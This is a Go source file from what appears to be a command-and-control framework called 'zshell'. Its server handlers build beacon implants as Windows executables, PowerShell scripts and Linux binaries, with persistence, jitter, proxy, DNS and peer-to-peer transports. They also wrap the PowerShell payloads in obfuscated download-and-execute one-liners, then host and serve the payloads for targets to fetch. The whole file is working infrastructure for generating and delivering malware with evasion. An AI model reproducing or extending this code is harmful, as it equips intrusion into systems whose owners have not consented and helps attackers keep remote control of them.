package server

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"log/slog"
	"net/http"
	"os"
	"path/filepath"
	"time"

	"github.com/gin-gonic/gin"
	"github.com/r0si/zshell/internal/obfuscation"
	"github.com/r0si/zshell/internal/payload"
	"github.com/r0si/zshell/internal/util"
)

// sha256OfFile returns the hex SHA-256 and size of the hosted payload so
// operators can verify resumed/relayed downloads before executing them.
func sha256OfFile(path string) (string, int64) {
	data, err := os.ReadFile(path)
	if err != nil {
		return "", 0
	}
	sum := sha256.Sum256(data)
	return hex.EncodeToString(sum[:]), int64(len(data))
}

func (s *Server) handleGeneratePS1(c *gin.Context) {
	var form struct {
		C2URL         string `form:"c2_url"`
		Protocol      string `form:"protocol"`
		Interval      int    `form:"interval"`
		Jitter        int    `form:"jitter"`
		BeaconTime    int    `form:"beacon_time"`
		UserAgent     string `form:"user_agent"`
		Persist       bool   `form:"persist"`
		SkipTLSVerify bool   `form:"skip_tls_verify"`
		Filename      string `form:"filename"`
		ListenerID    uint   `form:"listener_id"`
		Proxy         string `form:"proxy"`
		CryptoKey     string `form:"crypto_key"`
		BeaconKey     string `form:"beacon_key"`
		// Obfuscation selects the PowerShell one-liner preset:
		// ""/none (legacy), light, standard, heavy. Empty = legacy.
		Obfuscation string `form:"obfuscation"`
		// PowerShellExe pins the launcher to powershell (5.1) or pwsh (7+).
		// Empty/auto keeps the previous random spelling.
		PowerShellExe string `form:"powershell_exe"`
	}
	if err := c.ShouldBind(&form); err != nil {
		respondError(c, http.StatusBadRequest, "Invalid request parameters")
		return
	}
	tenantID := s.currentTenantID(c)

	// Listener is required
	if form.ListenerID == 0 {
		respondError(c, http.StatusBadRequest, "listener is required")
		return
	}

	resolved, err := s.resolveListenerForRequest(c, form.ListenerID)
	if err != nil {
		respondError(c, http.StatusBadRequest, "Invalid listener configuration")
		return
	}
	form.C2URL = resolved.C2URL
	form.Protocol = resolved.Protocol

	interval := form.Interval
	if form.BeaconTime > 0 {
		interval = form.BeaconTime
	}

	beaconKey := form.BeaconKey
	if beaconKey == "" {
		beaconKey = s.serverBeaconKey()
	}

	regSecretID, regSecretB64, beaconKey, err := s.ensureV3RegSecret(beaconKey, tenantID)
	if err != nil {
		// Keep the raw error in the log: it names key material and paths, which
		// must not travel to the client even for an authenticated operator.
		slog.Error("Registration secret setup failed", "err", err)
		respondError(c, http.StatusInternalServerError, sanitizeError(err, "Registration secret"))
		return
	}

	cfg := payload.ImplantConfig{
		C2URL:           form.C2URL,
		Protocol:        form.Protocol,
		BeaconTransport: resolved.BeaconTransport,
		Interval:        interval,
		Jitter:          form.Jitter,
		UserAgent:       form.UserAgent,
		Persist:         form.Persist,
		SkipTLSVerify:   form.SkipTLSVerify,
		Filename:        form.Filename,
		Debug:           false,
		ListenerID:      form.ListenerID,
		Proxy:           form.Proxy,
		CryptoKey:       form.CryptoKey,
		BeaconKey:       beaconKey,
		RegSecretID:     regSecretID,
		RegSecret:       regSecretB64,
	}
	// One-liner agents use the same shaping snapshot as binary builds and the
	// live network config, so the listener's profile is baked consistently
	// for every payload type.
	setOneLinerShaping(&cfg, form.ListenerID, s)

	ps1Code, err := payload.GeneratePowerShellSource(cfg, s.implantDataDir())
	if err != nil {
		s.logBuild(tenantID, "windows", "ps1", form.C2URL, form.ListenerID, form.Filename, "failed", "build error", "")
		respondError(c, http.StatusInternalServerError, sanitizeError(err, "Payload generation"))
		return
	}

	psOpts := obfuscation.PresetForLevel(form.Obfuscation)
	if exe, ok := normalizePowerShellExe(form.PowerShellExe); !ok {
		respondError(c, http.StatusBadRequest, "Invalid powershell_exe")
		return
	} else {
		psOpts.LauncherExe = exe
	}
	oneLiner := obfuscation.GenerateCommandLineOneLinerWithOptions(ps1Code, psOpts)

	s.logBuild(tenantID, "windows", "ps1", form.C2URL, form.ListenerID, form.Filename, "success", "", "")
	respond(c, gin.H{

		"code":            oneLiner,
		"original_length": len(ps1Code),
		"obfuscated_len":  len(oneLiner),
		"obfuscation":     form.Obfuscation,
	})
}

// handleGenerateOneLiner generates a payload and returns 10+ one-liner variants
func (s *Server) handleGenerateOneLiner(c *gin.Context) {
	var form struct {
		C2URL           string `form:"c2_url"`
		Protocol        string `form:"protocol"`
		BeaconTransport string `form:"beacon_transport"`
		Interval        int    `form:"interval"`
		Jitter          int    `form:"jitter"`
		BeaconTime      int    `form:"beacon_time"`
		UserAgent       string `form:"user_agent"`
		Persist         bool   `form:"persist"`
		SkipTLSVerify   bool   `form:"skip_tls_verify"`
		ListenerID      uint   `form:"listener_id"`
		PayloadType     string `form:"payload_type"` // "exe", "ps1", "linux"
		Proxy           string `form:"proxy"`
		CryptoKey       string `form:"crypto_key"`
		BeaconKey       string `form:"beacon_key"`
		P2PMode         string `form:"p2p_mode"`
		P2PParent       string `form:"p2p_parent"`
		P2PListenAddr   string `form:"p2p_listen_addr"`
		DNSDomain       string `form:"dns_domain"`
		DNSServer       string `form:"dns_server"`
		// Architecture is the GOARCH for exe/linux variants. It has to be
		// parsed here: ValidateImplantBuild rejects an empty architecture, so
		// leaving it out made every /generate/one-liner exe/linux request fail
		// with 500 "architecture \"\" is not supported" instead of building.
		Architecture string `form:"architecture"`
		// Obfuscation selects the PowerShell one-liner preset for the
		// self-contained Base64 variant: ""/none (legacy), light, standard, heavy.
		Obfuscation   string `form:"obfuscation"` // preset applies to the self-contained Base64 variant
		PowerShellExe string `form:"powershell_exe"`
	}
	if err := c.ShouldBind(&form); err != nil {
		respondError(c, http.StatusBadRequest, "Invalid request parameters")
		return
	}
	tenantID := s.currentTenantID(c)

	payloadType := form.PayloadType
	if payloadType == "" {
		payloadType = "exe"
	}

	// Validate and get listener
	isP2P := form.P2PMode == "parent" || form.P2PMode == "child"
	isDNS := form.DNSDomain != "" || form.DNSServer != ""

	if !isP2P && !isDNS && form.ListenerID == 0 {
		respondError(c, http.StatusBadRequest, "listener or DNS/P2P config is required")
		return
	}

	if !isP2P && !isDNS {
		resolved, err := s.resolveListenerForRequest(c, form.ListenerID)
		if err != nil {
			respondError(c, http.StatusBadRequest, "Invalid listener configuration")
			return
		}
		// The PowerShell template dials exactly one endpoint, so appending a
		// comma-separated failover list would break it. Go-built one-liners
		// (exe/linux) use the same multi-C2 loader as the binary generator.
		if payloadType == "ps1" {
			form.C2URL = resolved.C2URL
		} else {
			merged, err := mergeC2URLList(resolved.C2URL, form.C2URL)
			if err != nil {
				respondError(c, http.StatusBadRequest, "Invalid C2 or failover URL: "+err.Error())
				return
			}
			form.C2URL = merged
		}
		form.Protocol = resolved.Protocol
		form.BeaconTransport = resolved.BeaconTransport
		if resolved.DNSDomain != "" {
			form.DNSDomain = resolved.DNSDomain
			if form.DNSServer == "" {
				form.DNSServer = resolved.DNSServer
			}
		}
	} else if isDNS && form.Protocol == "" {
		form.Protocol = "dns"
		form.BeaconTransport = "dns"
	}

	interval := form.Interval
	if form.BeaconTime > 0 {
		interval = form.BeaconTime
	}

	p2pMode := ""
	p2pParent := ""
	p2pListenAddr := ""
	if form.P2PMode == "parent" {
		p2pMode = "tcp"
		if form.P2PListenAddr != "" {
			p2pListenAddr = form.P2PListenAddr
		}
	} else if form.P2PMode == "child" {
		p2pParent = form.P2PParent
		form.Protocol = "http"
		form.BeaconTransport = "tcp"
	}

	beaconKey := form.BeaconKey
	if beaconKey == "" {
		beaconKey = s.serverBeaconKey()
	}

	regSecretID, regSecretB64, beaconKey, err := s.ensureV3RegSecret(beaconKey, tenantID)
	if err != nil {
		// Keep the raw error in the log: it names key material and paths, which
		// must not travel to the client even for an authenticated operator.
		slog.Error("Registration secret setup failed", "err", err)
		respondError(c, http.StatusInternalServerError, sanitizeError(err, "Registration secret"))
		return
	}

	cfg := payload.ImplantConfig{
		C2URL:           form.C2URL,
		Protocol:        form.Protocol,
		BeaconTransport: form.BeaconTransport,
		// parseArchitecture defaults "" to amd64, which is what the binary
		// generate endpoints do through buildImplantConfig. Without it the
		// exe/linux branches died in ValidateImplantBuild.
		Architecture:  parseArchitecture(form.Architecture),
		Interval:      interval,
		Jitter:        form.Jitter,
		UserAgent:     form.UserAgent,
		Persist:       form.Persist,
		SkipTLSVerify: form.SkipTLSVerify,
		Filename:      "zshell_beacon",
		Debug:         false,
		ListenerID:    form.ListenerID,
		P2PMode:       p2pMode,
		P2PParent:     p2pParent,
		P2PListenAddr: p2pListenAddr,
		DNSDomain:     form.DNSDomain,
		DNSServer:     form.DNSServer,
		Proxy:         form.Proxy,
		CryptoKey:     form.CryptoKey,
		BeaconKey:     beaconKey,
		RegSecretID:   regSecretID,
		RegSecret:     regSecretB64,
	}
	// Match the binary build and live network config: one shaping snapshot,
	// resolved for the listener's profile (request shaping, pools and cover).
	setOneLinerShaping(&cfg, form.ListenerID, s)

	agentsDir := filepath.Join(s.rawDataDir(), "agents")
	if !filepath.IsAbs(agentsDir) {
		if abs, err := filepath.Abs(agentsDir); err == nil {
			agentsDir = abs
		}
	}

	// Generate the payload
	var (
		genPath  string
		genErr   error
		ps1Code  string
		filename string
		format   string
	)
	switch payloadType {
	case "exe":
		genPath, genErr = s.withBuildSlot(c.Request.Context(), func(ctx context.Context) (string, error) { return payload.GenerateWindowsEXE(ctx, cfg, agentsDir) })
		filename = "beacon.exe"
		format = "exe"
	case "ps1":
		ps1Code, genErr = payload.GeneratePowerShellSource(cfg, s.implantDataDir())
		filename = "beacon.ps1"
		format = "ps1"
	case "linux":
		genPath, genErr = s.withBuildSlot(c.Request.Context(), func(ctx context.Context) (string, error) { return payload.GenerateLinuxELF(ctx, cfg, agentsDir) })
		filename = "beacon.elf"
		format = "elf"
	default:
		respondError(c, http.StatusBadRequest, "invalid payload_type, must be exe, ps1, or linux")
		return
	}

	if genErr != nil {
		// The 5xx body is sanitized, so this log line is the ONLY place the
		// real cause (missing toolchain, ldflags conflict, ...) is visible.
		// Without it /generate/one-liner answered a bare "Payload generation
		// failed" and the operator had nothing to act on.
		slog.Error("One-liner payload generation failed", "format", format, "payload_type", payloadType, "err", genErr)
		s.logBuild(tenantID, format, "oneliner", form.C2URL, form.ListenerID, filename, "failed", "build error", "")
		respondError(c, http.StatusInternalServerError, sanitizeError(genErr, "Payload generation"))
		return
	}

	// Validate the request Host BEFORE anything touches the filesystem: it is
	// attacker-controlled and ends up inside the PowerShell/curl commands, and the
	// previous order wrote the hosted payload first and only then rejected a spoofed
	// Host - leaving a directory behind for every rejected request.
	scheme := "http"
	if c.Request.TLS != nil {
		scheme = "https"
	}
	requestHost, ok := sanitizeRequestHost(c.Request.Host)
	if !ok {
		s.logBuild(tenantID, format, "oneliner", form.C2URL, form.ListenerID, filename, "failed", "invalid Host header", "")
		respondError(c, http.StatusBadRequest, "invalid Host header")
		return
	}

	// Copy the payload to the hosted payloads directory for download. The helper refuses
	// an empty data_dir rather than writing a RELATIVE "payloads" directory next to
	// whatever cwd the process started in.
	payloadsDir, err := s.hostedPayloadsDir()
	if err != nil {
		s.logBuild(tenantID, format, "oneliner", form.C2URL, form.ListenerID, filename, "failed", "build error", "")
		respondError(c, http.StatusInternalServerError, sanitizeError(err, "Payload generation"))
		return
	}
	if err := os.MkdirAll(payloadsDir, 0750); err != nil {
		s.logBuild(tenantID, format, "oneliner", form.C2URL, form.ListenerID, filename, "failed", "build error", "")
		respondError(c, http.StatusInternalServerError, sanitizeError(err, "Payload generation"))
		return
	}

	payloadID := util.NewString()
	payloadSubDir := filepath.Join(payloadsDir, payloadID)
	if err := os.MkdirAll(payloadSubDir, 0750); err != nil {
		s.logBuild(tenantID, format, "oneliner", form.C2URL, form.ListenerID, filename, "failed", "build error", "")
		respondError(c, http.StatusInternalServerError, sanitizeError(err, "Payload generation"))
		return
	}

	hostPath := filepath.Join(payloadSubDir, filename)

	if payloadType == "ps1" {
		if err := os.WriteFile(hostPath, []byte(ps1Code), 0600); err != nil {
			s.logBuild(tenantID, format, "oneliner", form.C2URL, form.ListenerID, filename, "failed", "build error", "")
			respondError(c, http.StatusInternalServerError, sanitizeError(err, "Payload generation"))
			return
		}
	} else {
		input, readErr := os.ReadFile(genPath)
		if readErr != nil {
			s.logBuild(tenantID, format, "oneliner", form.C2URL, form.ListenerID, filename, "failed", "build error", "")
			respondError(c, http.StatusInternalServerError, sanitizeError(readErr, "Payload generation"))
			return
		}
		if err := os.WriteFile(hostPath, input, 0600); err != nil {
			s.logBuild(tenantID, format, "oneliner", form.C2URL, form.ListenerID, filename, "failed", "build error", "")
			respondError(c, http.StatusInternalServerError, sanitizeError(err, "Payload generation"))
			return
		}
	}

	// Build the download URL from the request; the Host was validated above, before the
	// payload was written.
	baseURL := fmt.Sprintf("%s://%s", scheme, requestHost)
	payloadURL := fmt.Sprintf("%s/payloads/%s/%s", baseURL, payloadID, filename)
	// Prefer the dedicated read-only payload host when it is running: the URL
	// then carries no console port, no API path and no session credential.
	hostedViaPayloadHost := false
	if dedicated, ok := s.payloadHostURL(payloadID, filename); ok {
		payloadURL = dedicated
		hostedViaPayloadHost = true
	}

	// Generate one-liner variants (verified variants carry the SHA-256 so the
	// target validates the payload after download/resume, before executing).
	payloadSHA, payloadSize := sha256OfFile(hostPath)
	psOpts := obfuscation.PresetForLevel(form.Obfuscation)
	if exe, ok := normalizePowerShellExe(form.PowerShellExe); !ok {
		respondError(c, http.StatusBadRequest, "Invalid powershell_exe")
		return
	} else {
		psOpts.LauncherExe = exe
	}
	oneLiners := buildOneLinersWithObfuscation(payloadType, ps1Code, payloadURL, hostPath, form.Proxy, payloadSHA, psOpts)

	// The original build artifact in data/agents is a duplicate of the hosted
	// payload copy and is never served again — register it for reaping.
	if genPath != "" {
		s.registerTransientArtifact(genPath)
	}

	s.logBuild(tenantID, format, "oneliner", form.C2URL, form.ListenerID, filename, "success", "", hostPath)
	respond(c, gin.H{

		"payload_id":   payloadID,
		"filename":     filename,
		"download_url": payloadURL,
		"payload_host": hostedViaPayloadHost,
		"sha256":       payloadSHA,
		"size":         payloadSize,
		"expires_at":   time.Now().Add(HostedPayloadTTL).UTC().Format(time.RFC3339),
		"types":        oneLiners,
	})
}

// handleServePayload serves hosted payload files for one-liner download
func (s *Server) handleServePayload(c *gin.Context) {
	payloadID := c.Param("id")
	filename := c.Param("filename")
	if payloadID == "" || filename == "" {
		c.String(http.StatusBadRequest, "Invalid path")
		return
	}

	dataDir := s.rawDataDir()
	payloadPath := filepath.Join(dataDir, "payloads", payloadID, filename)
	allowedDir := filepath.Join(dataDir, "payloads")
	if err := validateFilePath(payloadPath, allowedDir); err != nil {
		c.String(http.StatusForbidden, "forbidden")
		return
	}
	if _, err := os.Stat(payloadPath); os.IsNotExist(err) {
		// c.String rather than a bare c.Status: an empty body leaves the status
		// unflushed on a recorder (and gives clients nothing to log).
		c.String(http.StatusNotFound, "not found")
		return
	}
	serveFileSafe(c, payloadPath, allowedDir, filename)
	// Delivery instrumentation: only a GET that actually completed with the
	// bytes counts as a download. A ranged/resumed fetch answers 206 and is
	// still a download; HEAD and 404/traversal refusals are not.
	st := c.Writer.Status()
	if c.Request.Method == http.MethodGet && (st == http.StatusOK || st == http.StatusPartialContent) {
		s.recordPanelPayloadDownload(c, payloadID, filename)
	}
}
